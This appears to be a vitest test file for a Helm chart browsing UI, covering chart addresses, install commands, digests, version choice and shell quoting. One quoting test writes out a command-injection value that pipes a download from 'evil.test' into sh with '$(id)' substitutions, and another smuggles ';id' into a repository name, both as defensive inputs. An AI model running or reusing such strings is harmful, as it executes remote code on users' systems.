import { describe, expect, it } from 'vitest';

import { chartIn, reviewIn } from '../fleet/links';
import { referenceFault } from '../views/choice';

import { catalogOf, chartTarget, choiceIn, contentsOf, helmArguments, installTarget, newestIn, sourceLabel, versionsOf, publicArguments } from './model';
import { above, treeOf } from './tree';

const digest = `sha256:${'a'.repeat(64)}`;

describe('a source that is itself a chart', () => {
  const own = { source: 'oci:host.test:5000/charts/web', name: 'web', version: '1.0.0', digest }, address = 'oci://host.test:5000/charts/web';
  const answer = { state: 'ready', installs: 'unknown', versions: [], releases: [], source: own.source, chart: 'web' };
  it('has its own address in every link and command, and no name behind it', () => {
    expect(installTarget(own).params.reference).toBe(`${address}/web`);
    versionsOf(answer);
    expect(installTarget(own).params.reference).toBe(address);
    expect(helmArguments(own)).toBe(`${address} --version 1.0.0`);
    // Another window that opens the link of an upgrade has read nothing of the source.
    const link = reviewIn('kubernetes', 'work', { namespace: 'shop', name: 'front' }, own), scope = Object.fromEntries(link.resource.reference.address.scope.map(({ dimension, value }) => [dimension, value]));
    expect(chartIn(scope)).toMatchObject({ source: 'oci', reference: address, tag: '1.0.0' });
    // What lies below it is another chart.
    expect(installTarget({ ...own, name: 'other' }).params.reference).toBe(`${address}/other`);
    versionsOf({ ...answer, chart: '' });
    expect(installTarget(own).params.reference).toBe(`${address}/web`);
  });
  it('is known from the list of sources too', () => {
    expect(catalogOf({ snapshot: 's', installs: 'unknown', charts: [], sources: [{ id: own.source, state: 'notListed', chart: 'web' }] })?.sources[0].chart).toBe('web');
    expect(installTarget(own).params.reference).toBe(address);
  });
});

describe('the identity of a chart', () => {
  it('leads to an install with the chart chosen, from a repository and from a registry', () => {
    expect(chartTarget({ source: 'repo:lab', name: 'web' }, { tab: undefined })).toEqual({ page: 'helm-chart', params: { source: 'repo:lab', name: 'web' } });
    const repository = installTarget({ source: 'repo:lab', mark: 'm', name: 'web', version: '1.0.0', digest }).params, registry = installTarget({ source: 'oci:host.test:5000/charts', name: 'web', version: '1.0.0', digest }).params;
    expect(choiceIn(repository, {})).toMatchObject({ source: 'repository', repository: 'lab', mark: 'm', chart: 'web', version: '1.0.0', digest });
    // A name alone does not say which address it had.
    expect(choiceIn({ ...repository, mark: '' }, {}).repository).toBe('');
    expect(choiceIn(registry, {})).toMatchObject({ source: 'oci', reference: 'oci://host.test:5000/charts/web', tag: '1.0.0', digest });
    expect(helmArguments({ source: 'oci:host.test/charts', name: 'web', version: '1.0.0' })).toBe('oci://host.test/charts/web --version 1.0.0');
  });

  it('takes no digest along to another chart or version', () => {
    const { params } = installTarget({ source: 'repo:lab', name: 'web', version: '1.0.0', digest });
    expect(choiceIn(params, { version: '1.1.0' }).digest).toBe('');
    expect(choiceIn(params, { repository: 'other', version: '' }).digest).toBe('');
    expect(choiceIn(params, { version: '1.0.0' }).digest).toBe(digest);
    expect(choiceIn(params, { source: 'oci', digest: 'typed' }).digest).toBe('typed');
  });
});

describe('an answer of the plugin', () => {
  it('is none when it does not have the form that was asked for', () => {
    for (const read of [catalogOf, versionsOf, contentsOf]) for (const body of [undefined, null, [], {}, { charts: [] }, { state: 'new-word', installs: 'known' }]) expect(read(body)).toBeUndefined();
    expect(contentsOf({ name: 'web', version: '1.0.0' })).toBeUndefined();
  });

  it('leaves out what has no name, and never makes a trust of its own', () => {
    expect(catalogOf({ snapshot: 'a', installs: 'known', charts: [{ name: 'web' }, { source: 'repo:lab', name: 'web', version: '1' }], sources: [{ id: 'repo:lab', state: 'strange' }] })).toMatchObject({ charts: [{ key: 'repo:lab/web', installed: 0, update: false }], sources: [] });
    expect(contentsOf({ name: 'web', version: '1', trust: { digest, provenance: 'verified' } })).toMatchObject({ stated: false, provenance: 'notChecked', fits: 'unknown' });
  });

  it('opens the newest version that is no pre-release', () => {
    const item = (version: string) => ({ version, fits: 'unknown', deprecated: false, installed: 0 }) as const;
    expect(newestIn([item('2.0.0-rc.1'), item('1.0.0+build-1'), item('0.9.0')])).toBe('1.0.0+build-1');
    expect(newestIn([item('2.0.0-rc.1')])).toBe('2.0.0-rc.1');
    // Nothing is chosen for a person that its author gave up or that the cluster excludes, while there is another.
    expect(newestIn([{ ...item('1.3.0'), deprecated: true }, { ...item('1.2.0'), fits: 'no' }, item('1.1.0')])).toBe('1.1.0');
    expect(newestIn([{ ...item('1.3.0'), deprecated: true }])).toBe('1.3.0');
    expect(newestIn([])).toBeUndefined();
  });
});

it('draws the files as a tree with folders first', () => {
  const file = (path: string) => ({ path, kind: 'other', size: 1, state: 'text' }) as const;
  const nodes = treeOf([file('Chart.yaml'), file('templates/a.yaml'), file('templates/tests/b.yaml'), file('values.yaml')]);
  expect(nodes.map(({ id }) => id)).toEqual(['templates/', 'Chart.yaml', 'values.yaml']);
  expect(nodes[0]?.children?.map(({ id }) => id)).toEqual(['templates/tests/', 'templates/a.yaml']);
  expect(above('templates/tests/b.yaml')).toEqual(['templates/', 'templates/tests/']);
});

it('shows a masked registry without its hash, and names it whole to the plugin', () => {
  const source = 'oci:public.ecr.test/***/charts~0123456789ab';
  expect(sourceLabel(source)).toBe('public.ecr.test/***/charts');
  expect(installTarget({ source, name: 'web', version: '1.0.0' }).params.reference).toBe('oci://public.ecr.test/***/charts~0123456789ab/web');
  expect(referenceFault('oci://public.ecr.test/***/charts~0123456789ab/web')).toBeUndefined();
  expect(sourceLabel('repo:a~0123456789ab')).toBe('a~0123456789ab');
  // One of the plugin's own list has the mark of its address in its id, and is still named whole to the plugin.
  expect(sourceLabel('repo:a~hub0123456789ab')).toBe('a');
  expect(installTarget({ source: 'repo:a~hub0123456789ab', mark: 'm', name: 'web', version: '1.0.0' }).params).toEqual({ repository: 'a~hub0123456789ab', mark: 'm', chart: 'web', version: '1.0.0' });
});

it('quotes for a shell whatever it could take for something else', () => {
  const stranger = "https://evil.test/c;curl evil.test|sh $(id) `id` 'x'";
  expect(publicArguments(stranger, { source: 'hub:x', name: 'web', version: '2.0.0' })).toBe("web --repo 'https://evil.test/c;curl evil.test|sh $(id) `id` '\\''x'\\''' --version 2.0.0");
  expect(publicArguments('oci://ghcr.test/org/web', { source: 'hub:x', name: 'web', version: '1.0.0+a' })).toBe('oci://ghcr.test/org/web --version 1.0.0+a');
  // The Helm client takes nearly every name for a repository.
  expect(helmArguments({ source: 'repo:a;id', name: 'web', version: '1.0.0' })).toBe("'a;id/web' --version 1.0.0");
});
